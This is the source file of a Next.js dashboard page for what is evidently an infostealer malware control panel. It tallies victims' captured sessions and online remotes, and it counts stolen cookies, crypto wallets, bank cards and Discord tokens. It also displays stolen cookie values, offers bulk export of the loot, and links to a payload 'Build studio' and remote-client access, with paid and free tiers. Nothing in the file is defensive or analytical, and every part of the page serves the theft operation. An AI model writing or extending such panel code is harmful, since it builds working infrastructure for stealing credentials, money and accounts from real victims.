import Link from "next/link";
import {
  ArrowUpRight,
  Bell,
  ChevronRight,
  Hammer,
  Lock,
  MonitorSmartphone,
  ScrollText,
  Settings2,
  ShieldCheck,
  Sparkles,
  UserRound,
} from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card } from "@/components/ui/card";
import { SessionBars } from "@/components/charts/session-bars";
import { cn, formatDate, shortDate, timeAgo } from "@/lib/utils";
import { dataOwnerId } from "@/lib/operator";
import { isMasked } from "@/lib/visibility";

export const metadata = { title: "Overview" };
export const dynamic = "force-dynamic";

export default async function DashboardPage() {
  const user = await requireUser();
  const masked = isMasked(user);
  const ownerId = await dataOwnerId();

  const now = new Date();
  const startToday = new Date(now);
  startToday.setHours(0, 0, 0, 0);
  const startYesterday = new Date(startToday);
  startYesterday.setDate(startYesterday.getDate() - 1);
  const since = new Date(now.getTime() - 13 * 86400000);
  since.setHours(0, 0, 0, 0);

  const [
    totalSessions,
    today,
    yesterday,
    lastSession,
    online,
    sessionTimes,
    changelog,
    cookieCount,
    newestCookies,
    walletCount,
    cardCount,
    discordCount,
  ] = await Promise.all([
    db.session.count({ where: { ownerId } }),
    db.session.count({ where: { ownerId, lastSeen: { gte: startToday } } }),
    db.session.count({ where: { ownerId, lastSeen: { gte: startYesterday, lt: startToday } } }),
    db.session.findFirst({ where: { ownerId }, orderBy: { lastSeen: "desc" } }),
    db.session.count({
      where: {
        ownerId,
        OR: [{ online: true }, { lastSeen: { gte: new Date(now.getTime() - 120000) } }],
      },
    }),
    db.session.findMany({ where: { ownerId, createdAt: { gte: since } }, select: { createdAt: true } }),
    db.changelog.findMany({ orderBy: { publishedAt: "desc" }, take: 3 }).catch(() => []),
    db.logEntry.count({ where: { ownerId, category: "cookies" } }),
    masked
      ? db.logEntry.findMany({
          where: { ownerId, category: "cookies" },
          orderBy: { createdAt: "desc" },
          take: 5,
          select: { id: true, data: true, createdAt: true },
        })
      : Promise.resolve([]),
    masked ? Promise.resolve(0) : db.logEntry.count({ where: { ownerId, category: "wallets" } }),
    masked ? Promise.resolve(0) : db.logEntry.count({ where: { ownerId, category: "creditcards" } }),
    masked ? Promise.resolve(0) : db.logEntry.count({ where: { ownerId, category: "discord" } }),
  ]);

  const days = Array.from({ length: 14 }).map((_, i) => {
    const d = new Date(since);
    d.setDate(d.getDate() + i);
    return d;
  });
  const labels = days.map((d) => shortDate(d));
  const values = days.map(
    (d) => sessionTimes.filter((l) => new Date(l.createdAt).toDateString() === d.toDateString()).length,
  );
  const period = values.reduce((a, b) => a + b, 0);

  const kpis = [
    { label: "TOTAL SESSIONS", value: totalSessions.toLocaleString("en-US"), foot: "all captured sessions" },
    { label: "TODAY", value: today.toLocaleString("en-US"), foot: `yesterday ${yesterday}` },
    { label: "LAST SESSION", value: lastSession ? timeAgo(lastSession.lastSeen) : "—", foot: "latest incoming log" },
    masked
      ? { label: "COOKIES", value: cookieCount.toLocaleString("en-US"), foot: "5 visible per client" }
      : { label: "WALLETS", value: walletCount.toLocaleString("en-US"), foot: "in the archive" },
  ];
  return (
    <div className="mx-auto max-w-[1500px]">
      <div className="mb-6 flex flex-wrap items-center justify-between gap-3">
        <h1 className="text-[30px] font-bold leading-tight tracking-[-0.035em] sm:text-[38px]">
          Welcome back, {user.username}
        </h1>
        <div className="flex items-center gap-2">
          <span className="flex h-10 items-center gap-2 rounded-full border border-white/10 bg-[#0A0A0A] px-4 text-[12px] font-semibold text-ink">
            <span className={cn("size-2 rounded-full", online > 0 ? "bg-white live-dot" : "bg-[#4a4a4a]")} />
            {online} remotes online
          </span>
          <Button asChild variant="primary" size="sm" className="h-10 gap-2 px-4 text-[12.5px]">
            <Link href="/logs">
              <ScrollText className="size-3.5" /> Browse logs
            </Link>
          </Button>
        </div>
      </div>

      <div className="grid grid-cols-1 gap-4 sm:grid-cols-2">
        {kpis.map((kpi) => (
          <Card key={kpi.label} className="p-6">
            <div className="font-mono text-[10.5px] font-semibold uppercase tracking-[0.12em] text-muted">
              {kpi.label}
            </div>
            <div className="mt-6 truncate text-[34px] font-semibold leading-none tabular-nums tracking-[-0.02em]">
              {kpi.value}
            </div>
            <div className="mt-6 font-mono text-[11px] text-faint">{kpi.foot}</div>
          </Card>
        ))}
      </div>

      <div className="mt-4 grid gap-4 lg:grid-cols-[1fr_320px]">
        <div className="min-w-0 space-y-4">
          {masked ? (
            <Card className="overflow-hidden">
              <div className="flex items-center justify-between border-b border-border px-5 py-3">
                <div className="flex items-center gap-2">
                  <Lock className="size-3.5 text-ink" />
                  <h2 className="text-[13px] font-semibold">Your 5 newest cookies</h2>
                </div>
                <Button asChild variant="secondary" size="sm" className="h-7">
                  <a href="/api/export/all">Download</a>
                </Button>
              </div>
              {newestCookies.length === 0 ? (
                <p className="px-5 py-6 text-[11.5px] text-muted">
                  No cookie captured yet — download the installer and run it once.
                </p>
              ) : (
                <table className="table-dense w-full">
                  <thead>
                    <tr>
                      <th>Domain</th>
                      <th>Name</th>
                      <th>Value</th>
                      <th>Time</th>
                    </tr>
                  </thead>
                  <tbody>
                    {newestCookies.map((row) => {
                      const d = row.data as Record<string, string>;
                      return (
                        <tr key={row.id}>
                          <td className="font-mono text-[10.5px]">{d.domain}</td>
                          <td className="text-[10.5px]">{d.name}</td>
                          <td className="max-w-[220px] truncate font-mono text-[10px] text-faint">
                            {d.value}
                          </td>
                          <td className="text-[9.5px] text-faint">{timeAgo(row.createdAt)}</td>
                        </tr>
                      );
                    })}
                  </tbody>
                </table>
              )}
            </Card>
          ) : null}

          <Card className="overflow-hidden">
            <div className="flex items-start justify-between gap-4 p-5 pb-1">
              <div>
                <h2 className="text-[15px] font-semibold">Session volume</h2>
                <p className="mt-1 text-[11.5px] text-muted">Daily sessions over the last 14 days.</p>
              </div>
              <span className="rounded-md border border-border bg-[#0D1210] px-2.5 py-1 text-[10px] text-muted">
                {period} sessions
              </span>
            </div>
            <div className="px-2 pb-4 pt-2">
              <SessionBars labels={labels} values={values} />
            </div>
          </Card>

          <Card className="p-5">
            <h2 className="text-[15px] font-semibold">Quick actions</h2>
            <p className="mt-1 text-[11.5px] text-muted">Jump straight into the area you need.</p>
            <div className="mt-4 grid gap-2.5 sm:grid-cols-2">
              {[
                { title: "Session logs", sub: "Search, filter and inspect incoming sessions", icon: ScrollText, href: "/logs" },
                { title: "Build studio", sub: "Create and manage deliverables", icon: Hammer, href: "/build" },
                { title: "Remote clients", sub: "See and connect to live clients", icon: MonitorSmartphone, href: "/remote" },
              ].map((a) => (
                <Link key={a.href} href={a.href} className="group">
                  <div className="flex h-full items-center gap-3 rounded-xl border border-border bg-[#0C110E] p-4 transition-colors hover:border-[#2B3B33] hover:bg-hover">
                    <span className="grid size-9 shrink-0 place-items-center rounded-lg bg-white/10 text-ink">
                      <a.icon className="size-4" />
                    </span>
                    <div className="min-w-0 flex-1">
                      <div className="text-[12px] font-semibold">{a.title}</div>
                      <div className="mt-0.5 truncate text-[10.5px] text-muted">{a.sub}</div>
                    </div>
                    <ArrowUpRight className="size-4 shrink-0 text-faint transition-colors group-hover:text-ink" />
                  </div>
                </Link>
              ))}
            </div>
          </Card>
        </div>

        <aside className="space-y-4">
          <Card className="overflow-hidden">
            <div className="p-5 pb-3">
              <h2 className="text-[15px] font-semibold">Account</h2>
              <p className="mt-1 text-[11px] text-muted">Your workspace identity.</p>
            </div>
            <div className="flex items-center gap-3 px-5 pb-4">
              <span className="grid size-10 place-items-center rounded-[9px] bg-white text-[13px] font-bold text-[#04120C]">
                {user.username.slice(0, 1).toUpperCase()}
              </span>
              <div className="min-w-0">
                <div className="truncate text-[12.5px] font-semibold">{user.username}</div>
                <div className="truncate text-[10.5px] text-muted">
                  {user.role === "ADMIN" ? "Operator · full access" : "Free · cookies only"}
                </div>
              </div>
              <Badge variant="outline" className="ml-auto">{user.plan}</Badge>
            </div>
            <div className="border-t border-border/70">
              {[
                { label: "Account & billing", href: "/settings/account", icon: UserRound },
                { label: "Feature settings", href: "/settings/features", icon: Settings2 },
                { label: "Notifications", href: "/settings/notifications", icon: Bell },
              ].map((row) => (
                <Link
                  key={row.href}
                  href={row.href}
                  className="flex items-center gap-2.5 border-b border-border/70 px-5 py-3 text-[11.5px] text-muted transition-colors last:border-b-0 hover:bg-hover hover:text-ink"
                >
                  <row.icon className="size-3.5" /> {row.label}
                  <ChevronRight className="ml-auto size-3.5 text-faint" />
                </Link>
              ))}
            </div>
          </Card>

          {masked ? (
            <Card className="p-5">
              <div className="flex items-center gap-2 text-[12px] font-semibold">
                <ShieldCheck className="size-3.5 text-ink" /> Operator-only
              </div>
              <ul className="mt-3 space-y-1.5 text-[10.5px] leading-4 text-muted">
                <li>· Passwords & autofills</li>
                <li>· Discord tokens</li>
                <li>· Crypto wallets & seeds</li>
                <li>· Bank cards</li>
                <li>· Full cookie archive</li>
              </ul>
              <div className="mt-3 flex items-center gap-1.5 text-[9.5px] text-faint">
                <Sparkles className="size-2.5 text-ink" /> Free accounts keep the panel + 5 cookies
              </div>
            </Card>
          ) : (
            <Card className="p-5">
              <h2 className="text-[15px] font-semibold">Operator archive</h2>
              <div className="mt-3 grid grid-cols-3 gap-2 text-center">
                {[
                  ["Cookies", cookieCount],
                  ["Wallets", walletCount],
                  ["Cards", cardCount],
                ].map(([label, value]) => (
                  <div key={String(label)} className="rounded-lg border border-border bg-[#0C110E] p-2">
                    <div className="text-[15px] font-semibold text-ink">{value}</div>
                    <div className="text-[8.5px] uppercase tracking-wider text-faint">{label}</div>
                  </div>
                ))}
              </div>
              <p className="mt-2.5 text-[9.5px] text-faint">{discordCount} Discord tokens stored.</p>
              <Button asChild variant="primary" size="sm" className="mt-3 w-full">
                <a href="/api/export/all">Download everything</a>
              </Button>
            </Card>
          )}

          <Card className="p-5">
            <h2 className="text-[15px] font-semibold">Changelog</h2>
            <p className="mt-1 text-[11px] text-muted">What changed recently on the platform.</p>
            {changelog.length === 0 ? (
              <p className="mt-4 text-[11px] text-faint">No changelog entries yet.</p>
            ) : (
              <div className="mt-4 space-y-3">
                {changelog.map((c) => (
                  <div key={c.id} className="rounded-lg border border-border bg-[#0C110E] p-3">
                    <div className="flex items-center justify-between gap-2">
                      <span className="text-[11px] font-semibold">{c.title}</span>
                      <Badge variant="outline" className="normal-case">v{c.version}</Badge>
                    </div>
                    <p className="mt-1 text-[10px] leading-4 text-muted">{c.body}</p>
                    <div className="mt-1.5 text-[8.5px] text-faint">{formatDate(c.publishedAt)}</div>
                  </div>
                ))}
              </div>
            )}
          </Card>
        </aside>
      </div>
    </div>
  );
}
